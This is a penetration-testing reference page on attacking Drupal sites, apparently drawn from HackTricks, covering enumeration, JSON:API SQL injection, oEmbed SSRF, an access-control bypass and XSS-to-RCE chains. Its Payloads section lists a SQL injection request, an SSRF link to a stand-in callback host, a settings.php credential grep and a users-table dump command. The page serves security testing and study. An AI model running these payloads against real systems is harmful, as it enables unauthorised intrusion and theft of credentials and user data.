# Drupal

`network-services-pentesting/pentesting-web/drupal/README.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/drupal/README.md)

> Fingerprinting and attacking Drupal CMS: version/user enumeration, exposed config, and recent core bugs (JSON:API PostgreSQL SQLi, oEmbed SSRF, bulk-action access bypass) up to admin RCE.

## Fire when you see (fingerprints)
- HTML meta generator: content="Drupal ..."
- Canonical node routes /node/<nodeid> (e.g. /node/1)
- /CHANGELOG.txt or /README.txt readable (older installs) revealing version e.g. 'Drupal 7.57'
- /user/register and /user/<id> user profile routes
- Exposed config sync files /config/sync/core.extension.yml, /core/core.services.yml
- /jsonapi/node/ resources (JSON:API enabled); Accept: application/vnd.api+json
- Default roles: Administrator, Authenticated User, Anonymous


## Detection
- Version: curl -s /CHANGELOG.txt | grep -m2 '' (newer installs block CHANGELOG.txt/README.txt)
- Meta: curl https://site | grep 'content="Drupal'
- User enum: profile probing /user/1,2,3 comparing status/body/redirect/timing; /user/register taken-name error; password-reset user-not-exist error
- Hidden pages: fuzz /node/FUZZ (1..1000)
- Installed modules: curl /config/sync/core.extension.yml and /config/sync/swiftmailer.transport.yml
- JSON:API SQLi: find published content type under /jsonapi/node/, compare an ordinary filter with equivalent true/false conditions, inspect the array KEY after filter[...][condition][value], not just the value — compare bodies not status codes
- oEmbed SSRF: when a 'Remote video' media item can be created/edited, submit attacker page URL in the media source and watch for server-side fetches
- Bulk-action bypass: with low-priv edit account, run a bulk action on a test node and verify field state with a separate read


## Exploitation
- JSON:API filter-array-key PostgreSQL SQL injection: SQL syntax injected in the array key reaches PostgreSQL via a core database-placeholder flaw (SA-CORE-2026-004 / CVE-2026-9082); PostgreSQL only, not MySQL/MariaDB
- oEmbed URL-discovery SSRF: host a page with <link rel=alternate type=application/json+oembed href=attacker-callback>, submit its URL as Remote video source; server fetches both URLs even if the media form later rejects the item (SA-CORE-2026-008)
- Bulk content actions crossing edit permissions: Publish/Unpublish/Promote to front page/Make sticky can change fields the account cannot edit individually (SA-CORE-2025-002)
- Admin web console -> RCE (see drupal-rce.md)
- XSS -> RCE via Drupalwned: creates admin user (privesc) and uploads backdoored template (RCE), Drupal 7.x-10.x
- Post-ex: read settings.php for DB creds + drupal_hash_salt; dump users table


## Escalation
- Low-severity bugs -> Critical via CMS exploitation chains (XSS->RCE)
- oEmbed discovery SSRF -> internal request forgery (see SSRF workflow)
- Config/settings.php disclosure -> DB credentials -> user table dump


## Payloads
```
GET /jsonapi/node/article?filter[f][condition][path]=title&filter[f][condition][operator]=IN&filter[f][condition][value][0]=probe
GET /jsonapi/node/article?filter[f][condition][path]=title&filter[f][condition][operator]=IN&filter[f][condition][value][1))/**/OR/**/TRUE/**/OR/**/1=1/**/OR/**/((1=1]=probe
oEmbed: <link rel="alternate" type="application/json+oembed" href="https://callback.example/oembed">
curl /config/sync/core.extension.yml ; curl /config/sync/swiftmailer.transport.yml
find / -name settings.php -exec grep "drupal_hash_salt|'database'|'username'|'password'|'host'" {} \;
mysql -u drupaluser --password='...' -e 'use drupal; select * from users'
```


## Tools
- droopescan scan drupal -u http://drupal-site.local (fingerprints version/plugins/themes; validate manually)
- Drupalwned (nowak0x01) XSS->RCE script, Drupal 7-10


## Notes
- JSON:API SQLi test is inconclusive if content type missing, JSON:API disabled, or backend is MySQL/MariaDB — use a false condition as second control, compare bodies
- oEmbed path depends on URL discovery; ordinary providers.json providers do not establish it; fix adds media_oembed_discovery_trusted_host_patterns
- Patched bulk-action versions require 'Administer content' permission


## Related
- drupal-rce.md
- ../../../pentesting-web/sql-injection/
- ../../../pentesting-web/ssrf-server-side-request-forgery/

